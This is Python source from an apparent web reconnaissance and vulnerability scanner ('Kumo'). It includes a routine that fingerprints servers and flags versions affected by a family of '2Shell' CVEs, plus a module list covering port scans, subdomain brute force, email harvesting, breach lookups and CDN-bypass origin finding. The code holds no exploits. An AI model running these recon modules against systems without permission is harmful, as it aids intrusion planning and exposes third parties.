    elif (iis or fp.get("powered_aspnet")) and not fp.get("aspnet_core"):
        add("nemesiis", "IIS detected: check for classic ASP.NET apps (NemesIIS)", "info",
            (f"IIS{' ' + iis if iis else ''} answered, but no classic ASP.NET signal was seen on the "
             f"homepage. Any classic ASP.NET app on this server needs the 2026-12-08 .NET Framework "
             f"update (CVE-2026-142748, CISA KEV)."), "CVE-2026-142748", confidence="fingerprint")
    if iis or fp.get("httpapi"):
        add("iis2bleed", "iis2bleed: HTTP.sys out-of-bounds read (CVE-2026-145705)", "low",
            ("This server answers through HTTP.sys (IIS or HTTPAPI). CVE-2026-145705 (CVSS 7.5) was fixed in "
             "the same 2026-12-08 Windows update; confirm it is installed."),
            "CVE-2026-145705", confidence="fingerprint")
    return findings


def scan_2shell(domain):
    """
    Check the target for the 2Shell family (2025-2026).

    Returns {findings, coverage, stack, severity_counts, ...}. coverage has one
    row per catalog entry with status vulnerable / verify / not_vulnerable /
    not_detected / not_remote, so a reader can see what was and wasn't tested.
    """
    if not HAS_REQUESTS:
        return {"error": "requests required"}
    home = _2s_get(domain, "/")
    home_text = _2s_text(home)
    base_sigs = _catchall_baseline(domain)
    brand = _site_brand(domain, home)
    fp = _2shell_fingerprint(home)
    findings, cov = [], {}

    def add(entry, name, severity, detail, cve=None, path="/", confidence="version-inference", **extra):
        f = {"name": name, "severity": severity, "path": path, "detail": detail,
             "entry": entry, "confidence": confidence}
        if cve:
            f["cve"] = cve
        f.update(extra)
        findings.append(f)
        return f

    # Independent probes, in parallel
    jobs = {
        "rules": lambda: _run_vuln_rules(domain, base_sigs, brand=brand, rules=_two_shell_rules()),
        "ncentral": lambda: _ncentral_check(domain),
        "plex": lambda: _plex_check(domain, fp.get("plex_hint")),
        "cacti": lambda: _cacti_check(domain, home_text),
        "cms": lambda: _once(("2shell-cms", domain), lambda: _cms_detect(domain, home=home, base_sigs=base_sigs)),
    }
    if fp.get("mastodon_hint"):
        jobs["mastodon"] = lambda: _mastodon_version(domain)
    if fp.get("sharepoint_hint") and not fp.get("sharepoint"):
        jobs["spcnf"] = lambda: _2s_text(_2s_get(domain, "/_vti_pvt/service.cnf", timeout=8), 5000)
    if fp.get("nginx") or fp.get("openresty"):
        jobs["h2"] = lambda: _supports_alpn(domain, 443, "h2")
    res = {}
    with concurrent.futures.ThreadPoolExecutor(max_workers=8) as ex:
        futs = {ex.submit(fn): k for k, fn in jobs.items()}
        for fu in concurrent.futures.as_completed(futs):
            try:
                res[futs[fu]] = fu.result()
            except Exception as e:
                res[futs[fu]] = None
                cov.setdefault(f"_error_{futs[fu]}", str(e)[:120])

    # ── rule-engine checks: React2Shell, NGINX2Root, vBulletin2Shell, PHP2Shell
    rule_hits = {f["rule_id"]: f for f in (res.get("rules") or [])}
    _entry_of = {"react2shell-rsc-flight": "react2shell", "nginx2root-http2": "nginx2shell",
                 "vbulletin2shell-old": "vbulletin2shell", "vbulletin2shell-patchlevel": "vbulletin2shell",
                 "php2shell-unpatched-php": "php2shell"}
    for rid, f in rule_hits.items():
        f = dict(f)
        f["entry"] = _entry_of.get(rid, rid)
        f["detail"] = f.pop("description", "")
        if rid == "php2shell-unpatched-php":
            f["cve"] = "CVE-2026-109618"
        findings.append(f)
        cov[f["entry"]] = ("vulnerable" if f["severity"] in ("critical", "high") else "verify",
                           f["name"])

    if "react2shell" not in cov:
        cov["react2shell"] = ("not_vulnerable", "The RSC probe got a patched or non-RSC answer.") \
            if fp.get("next") or fp.get("node") else ("not_detected", "No React Server Components seen.")
    if "php2shell" not in cov:
        cov["php2shell"] = ("not_vulnerable", f"PHP {fp['php']} carries the fix") if fp.get("php") \
            else ("not_detected", "No PHP version advertised.")
    if "vbulletin2shell" not in cov:
        cov["vbulletin2shell"] = ("not_detected", "No vBulletin generator tag.")

    # ── NGINX2Shell beyond the HTTP/2 rule
    if "nginx2shell" not in cov:
        nv, orv = fp.get("nginx"), fp.get("openresty")
        if nv and _vcmp(nv, "0.5.33") >= 0 and _vcmp(nv, "1.31.8") <= 0 and not (
                (nv.startswith("1.30.") and _vcmp(nv, "1.30.7") >= 0)):
            add("nginx2shell", "NGINX2Shell: nginx version in the affected range (config dependent)",
                "medium", (f"nginx {nv} predates the 1.30.7 / 1.31.9 fixes. HTTP/2 isn't negotiated, so the "
                           f"headline CVE-2026-123007 doesn't apply, but CVE-2026-123634, CVE-2026-121810 and "
                           f"CVE-2026-113425 depend on HTTP/3, resolver and mail-proxy settings. Debian, Ubuntu "
                           f"and RHEL backport fixes without changing the version: check the package."),
                cve="CVE-2026-123634")
            cov["nginx2shell"] = ("verify", f"nginx {nv}, no HTTP/2")
        elif orv and _v4lt(orv, "1.31.9.1"):
            h2 = res.get("h2")
            add("nginx2shell", f"NGINX2Shell: OpenResty {orv} predates 1.31.9.1",
                "high" if h2 else "medium",
                (f"OpenResty {orv} bundles an affected nginx core; 1.31.9.1 (2026-11-23) carries the fixes. "
                 f"HTTP/2 is {'on, so CVE-2026-123007 applies' if h2 else 'off; the other CVEs depend on config'}."),
                cve="CVE-2026-123007")
            cov["nginx2shell"] = ("vulnerable" if h2 else "verify", f"OpenResty {orv}")
        elif nv or orv:
            cov["nginx2shell"] = ("not_vulnerable", f"{'nginx ' + nv if nv else 'OpenResty ' + orv} carries the fix")
        else:
            cov["nginx2shell"] = ("not_detected", "No nginx version advertised.")

    # ── WordPress family
    det = res.get("cms") or {}
    wp_entries = ("wp2shell", "xss2shell", "upload2shell", "comment2shell", "click2shell")
    if det.get("cms") == "wordpress":
        ver = _once(("2shell-wpver", domain),
                    lambda: _cms_version(domain, "wordpress", home=home, base_sigs=base_sigs))
        v = (ver or {}).get("version")
        if v:
            _wp_two_shell_checks(v, findings, cov)
        else:
            for e in wp_entries:
                cov[e] = ("verify", "WordPress detected, version hidden")
            add("wp2shell", "WordPress detected, version hidden: check the 2Shell releases", "info",
                ("WordPress is running but doesn't show its version. WP2Shell (KEV), XSS2Shell, "
                 "Upload2Shell, Comment2Shell and Click2Shell are all fixed in 7.1.1 / 7.0.5 / 6.9.8 or later; "
                 "newest are 7.1.5 / 7.0.9 / 6.9.12 / 6.8.13."), confidence="fingerprint")
    else:
        for e in wp_entries:
            cov.setdefault(e, ("not_detected", "No WordPress."))
    cov.setdefault("upload2shell", ("not_detected", "No WordPress."))

    # ── N-central
    nc = res.get("ncentral") or {}
    if nc.get("detected"):
        v, legacy = nc.get("version"), nc.get("legacy_api") or []
        stale = " A patched server can keep showing an old number; confirm against N-able's guidance."
        if v:
            if _v4lt(v, "2026.4.1.26"):
                add("able2shell", f"Able2Shell: N-central {v} predates 2026.4 HF2", "critical",
                    f"N-central {v} is affected by the Able2Shell chain (public PoC). Install HF4 "
                    f"(2026.4.1.40); agents and probes need the same build.{stale}",
                    cve="CVE-2026-125883", path="/login")
                cov["able2shell"] = ("vulnerable", f"N-central {v}")
            else:
                cov["able2shell"] = ("not_vulnerable", f"N-central {v}")
            if _v4lt(v, "2026.4.1.39"):
                add("4everable2shell", f"4EverAble2Shell: N-central {v} still has the Legacy API",
                    "critical" if legacy else "high",
                    (f"N-central before HF3 (2026.4.1.39) keeps the Legacy API, the entry point of "
                     f"4EverAble2Shell (Apache Axis CVE-2026-90436, CISA KEV, used to plant miners). "
                     + (f"Legacy API endpoints answer: {', '.join(legacy)}. " if legacy else
                        "The Legacy API WSDL didn't answer, so it may be turned off. ")
                     + f"Install HF4 (2026.4.1.40).{stale}"),
                    cve="CVE-2026-90436", path=legacy[0] if legacy else "/login")
                cov["4everable2shell"] = ("vulnerable" if legacy else "verify", f"N-central {v}")
            else:
                cov["4everable2shell"] = ("not_vulnerable", f"N-central {v}")
        else:
            add("able2shell", "N-central console exposed, version hidden", "high",
                ("An N-central login page answered but its build isn't visible. Compare the console build "
                 "with 2026.4.1.40 (HF4)."
                 + (f" Legacy API endpoints answer: {', '.join(legacy)}, which HF3+ removes." if legacy else "")),
                cve="CVE-2026-90436" if legacy else None, path="/login", confidence="fingerprint")
            cov["able2shell"] = ("verify", "N-central, version hidden")
            cov["4everable2shell"] = ("vulnerable" if legacy else "verify",
                                      "Legacy API answers" if legacy else "N-central, version hidden")
    else:
        cov["able2shell"] = cov["4everable2shell"] = ("not_detected", "No N-central console.")

    # ── Plex
    px = res.get("plex")
    if px:
        v = px["version"]
        if _v4lt(v, "1.43.3.10861"):
            add("plex2shell", f"Plex2Shell: Plex Media Server {v.split('-')[0]} predates 1.43.3.10861",
                "critical", (f"Plex Media Server {v} is affected by the Plex2Shell chain (CISA KEV, widely "
                             f"exploited for miners and proxies). Update to 1.43.6.11212 or later and keep "
                             f"port 32400 off the internet if remote access isn't needed."),
                cve="CVE-2026-96652", path=px["url"])
            cov["plex2shell"] = ("vulnerable", f"Plex {v}")
        else:
            if _v4lt(v, "1.43.6.11212"):
                add("plex2shell", f"Plex Media Server {v.split('-')[0]}: newer security release available",
                    "info", "Plex2Shell is fixed in this build; 1.43.6.11212 adds two more security fixes.",
                    path=px["url"])
            cov["plex2shell"] = ("not_vulnerable", f"Plex {v}")
    else:
        cov["plex2shell"] = ("not_detected", "No Plex /identity on 32400.")

    # ── Cacti
    ca = res.get("cacti")
    if ca:
        v = ca.get("version")
        affected = v is None or _vcmp(v, "1.2.31") <= 0
        if ca.get("guest") and affected:
            add("4http2shell", "4HTTP2Shell: Cacti guest access on, unauthenticated RCE chain", "critical",
                (f"Cacti {v or '(version hidden)'} serves graph_view.php without a login, the entry point of "
                 f"the public 4HTTP2Shell chain (exploited since 2026-11-27). Set Guest User to 'No User' and "
                 f"update to 1.2.32 or apply commit 8910e2a."),
                path=ca["base"] + "graph_view.php", advisory="GHSA-5x85-g4vc-gq53")
            cov["4http2shell"] = ("vulnerable", f"Cacti {v or '?'} with guest access")
        elif v and affected:
            add("4http2shell", f"4HTTP2Shell: Cacti {v} (needs any login; guest off)", "high",
                (f"Cacti {v} has the SQL injection behind 4HTTP2Shell for any logged-in user. Guest access is "
                 f"off, so the unauthenticated path is closed. Update to 1.2.32; a 1.2.31 with commit 8910e2a "
                 f"applied keeps its version number."), path=ca["base"], advisory="GHSA-5x85-g4vc-gq53")
            cov["4http2shell"] = ("vulnerable", f"Cacti {v}")
        elif v:
            cov["4http2shell"] = ("not_vulnerable", f"Cacti {v}")
        else:
            add("4http2shell", "Cacti login exposed, version hidden", "medium",
                "Confirm Cacti 1.2.32 or the 1.2.31 patch (commit 8910e2a) and keep guest access off.",
                path=ca["base"], confidence="fingerprint", advisory="GHSA-5x85-g4vc-gq53")
            cov["4http2shell"] = ("verify", "Cacti, version hidden")
    else:
        cov["4http2shell"] = ("not_detected", "No Cacti login.")

    # ── ToolShell
    sp_raw = fp.get("sharepoint")
    if not sp_raw and res.get("spcnf"):
        m = re.search(r'vti_extenderversion:SR\|([\d.]+)', res["spcnf"])
        sp_raw = m.group(1) if m else None
    if sp_raw:
        status, prod, why = _toolshell_eval(sp_raw)
        if status == "vulnerable":
            add("toolshell", f"ToolShell: {prod} predates the July 2025 fix (CVE-2025-53770)", "critical",
                (f"{why} ToolShell is pre-auth RCE, mass-exploited since July 2025 (CISA KEV). Patch, turn on "
                 f"AMSI in Full Mode and rotate the ASP.NET machine keys, since stolen keys outlive the patch."),
                cve="CVE-2025-53770", path="/_layouts/15/ToolPane.aspx")
        elif status == "verify":
            add("toolshell", f"ToolShell: {prod}, patch level not visible", "medium",
                f"{why} Also rotate the machine keys if the farm was exposed before patching.",
                cve="CVE-2025-53770", confidence="fingerprint")
        cov["toolshell"] = (status if status != "patched" else "not_vulnerable", why)
    elif fp.get("sharepoint_hint"):
        cov["toolshell"] = ("verify", "SharePoint paths seen, build not visible")
    else:
        cov["toolshell"] = ("not_detected", "No SharePoint.")

    # ── Ruby2Shell + KindaRails2Shell
    rv = fp.get("ruby_version")
    mv = res.get("mastodon")
    ruby_hit = False
    if rv and _ruby_eval(rv):
        add("ruby2shell", f"Ruby2Shell: Ruby {rv} is affected (CVE-2026-132825)", "high",
            (f"The server reports Ruby {rv}, {_ruby_eval(rv)}. Fixed in 3.3.14 / 3.4.13 / 4.0.10. "
             f"Rails and Sinatra apps are reachable without a login when they handle legacy single-byte "
             f"encodings. Distribution backports keep the old version: check the package."),
            cve="CVE-2026-132825")
        cov["ruby2shell"] = ("vulnerable", f"Ruby {rv}")
        ruby_hit = True
    if mv:
        if mv.startswith("4.7.") and _vcmp(mv, "4.7.6") < 0:
            add("ruby2shell", f"Ruby2Shell: Mastodon {mv} ships an affected Ruby", "high",
                f"Mastodon {mv} predates 4.7.6, the release that bundles the fixed Ruby.",
                cve="CVE-2026-132825", path="/api/v1/instance")
            cov["ruby2shell"] = ("vulnerable", f"Mastodon {mv}")
            ruby_hit = True
        elif _vcmp(mv, "4.7.6") < 0:
            add("ruby2shell", f"Ruby2Shell: Mastodon {mv}, check the bundled Ruby", "medium",
                (f"Mastodon {mv} is on an older branch; 4.7.6 is the release named with the fix. Confirm the "
                 f"Ruby runtime is 3.3.14 / 3.4.13 / 4.0.10 or a patched distribution build."),
                cve="CVE-2026-132825", path="/api/v1/instance", confidence="version-inference")
            cov["ruby2shell"] = ("verify", f"Mastodon {mv}")
            ruby_hit = True
        elif not ruby_hit:
            cov["ruby2shell"] = ("not_vulnerable", f"Mastodon {mv}")
            ruby_hit = True
    if not ruby_hit:
        apps = (["GitLab (fixed 19.6.1 / 19.5.8 / 19.4.10 and backports)"] if fp.get("gitlab") else []) + \
               ([f"Discourse {fp['discourse']} (rebuild on base image 2.0.20261119-0203+)"] if fp.get("discourse") else [])
        if apps or fp.get("ruby"):
            sig = "; ".join(apps + list(fp.get("ruby") or []))
            add("ruby2shell", "Ruby runtime detected: confirm the Ruby2Shell fix", "info",
                (f"{sig}. Ruby 3.3.0-3.3.13, 3.4.0-3.4.12 and 4.0.0-4.0.9 are affected by CVE-2026-132825; "
                 f"the version isn't visible from outside."), cve="CVE-2026-132825", confidence="fingerprint")
            cov["ruby2shell"] = ("verify", sig[:80])
        else:
            cov["ruby2shell"] = ("not_detected", "No Ruby stack seen.")
    if fp.get("active_storage"):
        add("kindarails2shell", "KindaRails2Shell: Rails Active Storage in use (CVE-2026-66066)", "medium",
            ("Pages link to /rails/active_storage/. Apps that accept uploads with the Vips processor (the "
             "default since Rails 7.0) need Rails 7.2.3.2 / 8.0.5.1 / 8.1.3.1 and libvips 8.13+. Rotate "
             "secrets if an affected build was exposed. Exploitation reported by hosting providers."),
            cve="CVE-2026-66066", confidence="fingerprint")
        cov["kindarails2shell"] = ("verify", "Active Storage paths seen")
    elif fp.get("rails"):
        cov["kindarails2shell"] = ("verify", "Rails seen, no Active Storage path")
    else:
        cov["kindarails2shell"] = ("not_detected", "No Rails.")

    # ── Node2Shell and Java2Shell (fingerprint only)
    n_sig = list(fp.get("node") or [])
    if fp.get("envoy"):
        n_sig.append(f"Envoy/Istio ({fp['envoy']})")
    if fp.get("aspnet_core"):
        n_sig.append(f".NET / Kestrel ({fp['aspnet_core']})")
    if n_sig:
        add("node2shell", "Brotli runtime detected: confirm the Node2Shell fix (CVE-2026-111497, KEV)", "info",
            (f"{'; '.join(dict.fromkeys(n_sig))}. Fixed in Node.js 22.23.4 / 24.22.1 / 26.12.1, Bun 1.4.4, "
             f".NET 8.0.33 / 9.0.22 / 10.0.14, Envoy 1.36.12 / 1.37.8 / 1.38.6 / 1.39.3, Istio 1.31.2 / "
             f"1.30.6. The runtime version isn't visible from outside."),
            cve="CVE-2026-111497", confidence="fingerprint")
        cov["node2shell"] = ("verify", "; ".join(n_sig)[:80])
    else:
        cov["node2shell"] = ("not_detected", "No Node.js, Bun, Envoy or Kestrel signal.")
    if fp.get("java"):
        add("java2shell", "Java runtime detected: confirm the Java2Shell fix (CVE-2026-114938)", "info",
            (f"{'; '.join(fp['java'])}. OpenJDK 17.0.6+ / 21 / 25 / 27 on x86-64 CPUs with AVX-512 VBMI are "
             f"affected; fixed in 17.0.21.1 / 21.0.13.1 / 25.0.5.1 / 27.0.1.1. Java 8 and 11 are not."),
            cve="CVE-2026-114938", confidence="fingerprint")
        cov["java2shell"] = ("verify", "; ".join(fp["java"])[:80])
    else:
        cov["java2shell"] = ("not_detected", "No Java signal.")

    cov["plc2shell"] = ("not_remote", "CODESYS runtime protocol, not HTTP. Check the ports module for 1217 / 11740.")
    cov["usb2shell"] = ("not_remote", "Needs physical USB access.")

    # coverage table in catalog order
    coverage = []
    for cid, name, cves, product, disclosed, kev, how in TWO_SHELL_CATALOG:
        st, why = cov.get(cid, ("not_detected", ""))
        coverage.append({"id": cid, "name": name, "cves": cves, "product": product,
                         "disclosed": disclosed, "kev": kev, "check": how,
                         "status": st, "detail": why})

    order = {"critical": 0, "high": 1, "medium": 2, "low": 3, "info": 4}
    findings.sort(key=lambda f: order.get(f.get("severity"), 5))
    counts = {}
    for f in findings:
        counts[f["severity"]] = counts.get(f["severity"], 0) + 1
    stack = sorted(k for k in fp if not k.endswith("_hint"))
    vuln = [c["name"] for c in coverage if c["status"] == "vulnerable"]
    return {
        "findings": findings, "coverage": coverage, "severity_counts": counts,
        "total_found": len(findings), "stack": stack,
        "fingerprint": {k: v for k, v in fp.items() if not k.endswith("_hint")},
        "vulnerable": vuln,
        "checked": sum(1 for c in coverage if c["status"] not in ("not_remote",)),
        "note": (f"{len(vuln)} of {len(coverage)} 2Shell entries look vulnerable." if vuln else
                 f"No 2Shell entry looks vulnerable ({sum(1 for c in coverage if c['status'] == 'verify')} "
                 f"need a manual check)."),
    }


ALL_MODULES = {
    "screenshot":      ("Website Screenshot",                    scan_screenshot),
    "dns":             ("DNS Records + Email Security",          scan_dns),
    "geo":             ("IP Geolocation & ASN",                  scan_geo),
    "whois":           ("WHOIS / RDAP Registration",             scan_whois),
    "ssl":             ("SSL/TLS Certificate",                   scan_ssl),
    "headers":         ("HTTP Security Headers",                 scan_headers),
    "wafw00f":         ("WAF Detection",      scan_wafw00f),
    "ports":           ("Port Scan (70+ ports + banners)",       scan_ports),
    "whatweb":         ("WhatWeb Deep Tech Detection",           scan_whatweb),
    "robots":          ("Robots/Security/Sitemap",               scan_robots),
    "endpoints":       ("Sensitive Endpoints (80+ paths)",       scan_endpoints),
    "nuclei":          (f"Vulnerability Scanner ({len(_all_vuln_rules())} checks)", scan_nuclei),
    "shodan":          ("Shodan InternetDB + CVEs",              scan_shodan),
    "censys":          ("Censys Hosts + Certificates",           scan_censys),
    "subdomains":      ("Subdomain Discovery", scan_subdomains),
    "brute":           ("Subdomain Brute Force",                 scan_bruteforce),
    "wayback":         ("Wayback Machine Archives",              scan_wayback),
    "email_harvest":   ("Email Harvester (open-source, no key)", scan_email_harvest),
    "breachintel":     ("Breach & Credential Intelligence",      scan_breachintel),
    "dorks":           ("Google Dorks (61)",                     generate_dorks),
    "osint":           ("OSINT Platform URLs (26)",              generate_osint_urls),
    "favicon":         ("Favicon Hash Fingerprinting",          scan_favicon),
    "cloud_buckets":   ("Cloud Bucket Finder (S3/Azure/GCP)",  scan_cloud_buckets),
    "js_secrets":      ("JS Secret Scanner",                   scan_js_secrets),
    "content_intel":   ("Content Intel (JS/HTML URL & info extractor)", scan_content_intel),
    "http_inspect":    ("HTTP Inspector (request/response headers)", scan_http_inspect),
    "api_fuzzer":      ("API Endpoint Fuzzer",                  scan_api_fuzzer),
    "cms":             ("CMS Deep Scan (WP/Joomla/Drupal/PrestaShop/Magento)", scan_cms),
    "panels":          ("Hosting Control Panels",              scan_control_panels),
    "takeover":        ("Subdomain Takeover",                  scan_takeover),
    "origin":          ("Origin IP Finder (CDN bypass)",       scan_origin),
    "surface":         ("Live Subdomain Sweep",                scan_surface),
    "2shell":          ("2Shell Family (2025-2026)", scan_2shell),
}

FAST_SKIP = {"wayback", "brute", "subdomains", "screenshot", "email_harvest",
             "nuclei", "cloud_buckets", "takeover", "surface"}  # slow modules skipped in fast mode

# Off unless asked for: the live subdomain sweep runs the header, CMS, panel and
# critical/high vuln checks on every live subdomain, so it is the longest and
# loudest module. Turn it on with --sweep (CLI), its pill (dashboard) or -m surface.
DEFAULT_OFF = {"surface"}


def default_modules(fast=False):
    """The modules a scan runs when none are named."""
    return [k for k in ALL_MODULES if k not in DEFAULT_OFF and not (fast and k in FAST_SKIP)]

def run_scan(domain, modules=None, fast=False, callback=None, user_agent=None, headers=None,
             proxy=None, rate=None, timeout=None, workers=None):
    """Run scan modules. callback(module_name, description, result) called per module."""
    domain = clean_domain(domain)
    if not domain:
        return None

    token = set_http_profile(domain, user_agent=user_agent, headers=headers)
    net = set_network_options(domain, proxy=proxy, rate=rate, timeout=timeout)
    cache = http_cache_begin(domain)
    try:
        return _run_scan(domain, modules, fast, callback, workers=workers)
    finally:
        http_cache_end(cache)
        clear_http_profile(domain, token)
        clear_network_options(net)


def _intel_ports(result, key):
    """Open ports reported by Shodan or Censys for the target's IPs."""
    out = set()
    holder = (result or {}).get("ips" if key == "shodan" else "ip_data", {}) or {}
    if isinstance(holder, dict):
        for ip_data in holder.values():
            for p in ((ip_data or {}).get("ports") or []):
                if isinstance(p, int):
                    out.add(p)
    return out


def _run_scan(domain, modules, fast, callback, workers=None):
    """
    Run modules in parallel, like the web UI does.

    The CLI used to run all modules one after another. It also never fed
    Shodan and Censys ports into the port scan, because "ports" comes before
    "shodan" in ALL_MODULES and so always ran first. Now the port scan waits
    for those two (when they are part of the run) and then scans their ports
    too.
    """
    if modules:
        to_run = {k: v for k, v in ALL_MODULES.items() if k in modules}
    else:
        picked = default_modules(fast)
        to_run = {k: v for k, v in ALL_MODULES.items() if k in picked}

    _once_reset(domain)
    shared_reset(domain)
    if "ports" in to_run and "panels" in to_run:
        shared_expect("ports", domain)      # the panel scan reuses it
    results = {}
    cb_lock = threading.Lock()
    workers = workers or _env_int("KUMO_WORKERS", 12, 1, 64)

    def _finish(key, desc, result):
        try:
            result = enrich_result(result)
        except Exception:
            pass
        results[key] = result
        if callback:
            with cb_lock:
                callback(key, desc, result)

    def _one(key, desc, func, wait_for=None):
        try:
            if key == "ports":
                extra = set()
                for fut_key, fut in (wait_for or {}).items():
                    try:
                        extra |= _intel_ports(fut.result(timeout=300), fut_key)
                    except Exception:
                        pass
                result = scan_ports(domain, extra_ports=extra or None)
            else:
                result = func(domain)
        except Exception as e:
            result = {"error": str(e)}
        if key == "ports":
            shared_put("ports", domain, result)
        _finish(key, desc, result)
        return result

    with concurrent.futures.ThreadPoolExecutor(max_workers=max(1, min(workers, len(to_run) or 1))) as ex:
        futs = {}
        for key in [k for k in to_run if k in ("shodan", "censys")]:
            desc, func = to_run[key]
            futs[key] = ex.submit(_one, key, desc, func)
        for key, (desc, func) in to_run.items():
            if key in futs:
                continue
            wait_for = {k: f for k, f in futs.items()} if key == "ports" else None
            futs[key] = ex.submit(_one, key, desc, func, wait_for)
        concurrent.futures.wait(list(futs.values()))

    return {k: results[k] for k in to_run if k in results}


# ═══════════════════════════════════════════════════════════════
# REPORTS: flatten, export (json/jsonl/csv/md), history, diff
# ═══════════════════════════════════════════════════════════════

def flatten_findings(results):
    """Every finding of every module as flat rows {module, severity, name, url, detail, ...}."""
    rows = []
    for mod, res in (results or {}).items():
        if not isinstance(res, dict):
            continue
        lists = []
        for key in ("findings", "secrets", "exposed", "issues"):
            v = res.get(key)
            if isinstance(v, list):
                lists.append((key, v))
        if mod == "email_security" or (mod == "ssl" and "issues" in res):
            pass
        for key, lst in lists:
            for f in lst:
                if not isinstance(f, dict):
                    continue
                name = f.get("name") or f.get("issue") or f.get("type") or f.get("bucket") or ""
                if key == "issues" and mod == "headers":
                    name = f"{f.get('header')}: {f.get('issue') or f.get('status')}"
                rows.append({
                    "module": mod,
                    "severity": (f.get("severity") or "info").lower(),
                    "name": str(name)[:200],
                    "url": f.get("url") or f.get("path") or f.get("file") or "",
                    "detail": str(f.get("detail") or f.get("description") or f.get("status") or f.get("value") or "")[:400],
                    "cve": f.get("cve") or "",
                    "kev": bool(f.get("kev")),
                    "epss": f.get("epss"),
                    "confidence": f.get("confidence") or "",
                })
    order = {"critical": 0, "high": 1, "medium": 2, "low": 3, "info": 4}
    rows.sort(key=lambda r: (not r["kev"], order.get(r["severity"], 5), r["module"], r["name"]))
    return rows


def build_report(domain, results, modules, elapsed):
    return {"tool": "Kumo", "target": domain,
            "timestamp": datetime.utcnow().replace(microsecond=0).isoformat() + "Z",
            "modules": list(modules), "duration": f"{elapsed:.1f}s",
            "findings": flatten_findings(results), "results": results}


def write_report(path, report):
    """Write a report; the format follows the extension (.json .jsonl .csv .md)."""
    ext = os.path.splitext(path)[1].lower()
    rows = report.get("findings") or flatten_findings(report.get("results"))
    if ext == ".jsonl":
        with open(path, "w", encoding="utf-8") as fh:
            for r in rows:
                fh.write(json.dumps({"target": report.get("target"), **r}, default=str) + "\n")
    elif ext == ".csv":
        import csv
        cols = ["target", "module", "severity", "name", "url", "detail", "cve", "kev", "epss", "confidence"]
        with open(path, "w", newline="", encoding="utf-8") as fh:
            w = csv.DictWriter(fh, fieldnames=cols)
            w.writeheader()
            for r in rows:
                w.writerow({"target": report.get("target"), **{k: r.get(k, "") for k in cols[1:]}})
    elif ext in (".md", ".markdown"):
        counts = {}
        for r in rows:
            counts[r["severity"]] = counts.get(r["severity"], 0) + 1
        lines = [f"# Kumo report: {report.get('target')}", "",
                 f"Scanned {report.get('timestamp')} in {report.get('duration')}, "
                 f"{len(report.get('modules') or [])} modules.", "",
                 "| Severity | Count |", "| --- | --- |"]
        for s in ("critical", "high", "medium", "low", "info"):
            if counts.get(s):
                lines.append(f"| {s} | {counts[s]} |")
        lines += ["", "## Findings", "", "| Severity | Module | Finding | Where | CVE |", "| --- | --- | --- | --- | --- |"]
        esc = lambda x: str(x or "").replace("|", "\\|").replace("\n", " ")
        for r in rows:
            cve = r["cve"] + (" (KEV)" if r["kev"] else "")
            lines.append(f"| {r['severity']} | {r['module']} | {esc(r['name'])} | {esc(r['url'])} | {esc(cve)} |")
        with open(path, "w", encoding="utf-8") as fh:
            fh.write("\n".join(lines) + "\n")
    else:
        with open(path, "w", encoding="utf-8") as fh:
            json.dump(report, fh, indent=2, default=str)
    return path


def _history_dir(domain):
    return os.path.join(os.path.expanduser("~"), ".kumo", "scans", re.sub(r'[^a-z0-9.\-]', '_', domain.lower()))


def save_history(report):
    """Keep every scan, so the next one can be diffed against it. Returns the path."""
    d = _history_dir(report["target"])
    os.makedirs(d, exist_ok=True)
    stem = os.path.join(d, report["timestamp"].replace(":", "").replace("-", ""))
    path, n = stem + ".json", 1
    while os.path.exists(path):
        path, n = f"{stem}-{n}.json", n + 1
    with open(path, "w", encoding="utf-8") as fh:
        json.dump(report, fh, default=str)
    return path


def load_previous(domain, ref="last", exclude=None):
    """The previous report: 'last' = newest saved scan (other than exclude), or a file path."""
    if ref and ref != "last":
        with open(ref, encoding="utf-8") as fh:
            return json.load(fh)
    d = _history_dir(domain)
    if not os.path.isdir(d):
        return None
    files = sorted(f for f in os.listdir(d) if f.endswith(".json"))
    files = [f for f in files if not exclude or os.path.join(d, f) != exclude]
    if not files:
        return None
    with open(os.path.join(d, files[-1]), encoding="utf-8") as fh:
        return json.load(fh)


def _report_sets(report):
    res = report.get("results") or {}
    subs = set((res.get("subdomains") or {}).get("subdomains") or [])
    subs |= {r.get("subdomain") for r in (res.get("brute") or {}).get("found") or [] if r.get("subdomain")}
    ports = set()
    for p in (res.get("ports") or {}).get("open") or []:
        if isinstance(p, dict) and p.get("port"):
            ports.add(int(p["port"]))
    finds = {(f["module"], f["name"]) for f in (report.get("findings") or flatten_findings(res))}
    return subs, ports, finds


def diff_reports(old, new):
    """What changed between two scans of the same target."""
    os_, op, of = _report_sets(old)
    ns, np_, nf = _report_sets(new)
    sev = {(f["module"], f["name"]): f["severity"] for f in (new.get("findings") or [])}
    return {
        "since": old.get("timestamp"),
        "new_subdomains": sorted(ns - os_), "gone_subdomains": sorted(os_ - ns),
        "new_ports": sorted(np_ - op), "closed_ports": sorted(op - np_),
        "new_findings": sorted([{"module": m, "name": n, "severity": sev.get((m, n), "info")}
                                for m, n in nf - of], key=lambda x: (x["module"], x["name"])),
        "fixed_findings": sorted([{"module": m, "name": n} for m, n in of - nf],
                                 key=lambda x: (x["module"], x["name"])),
    }
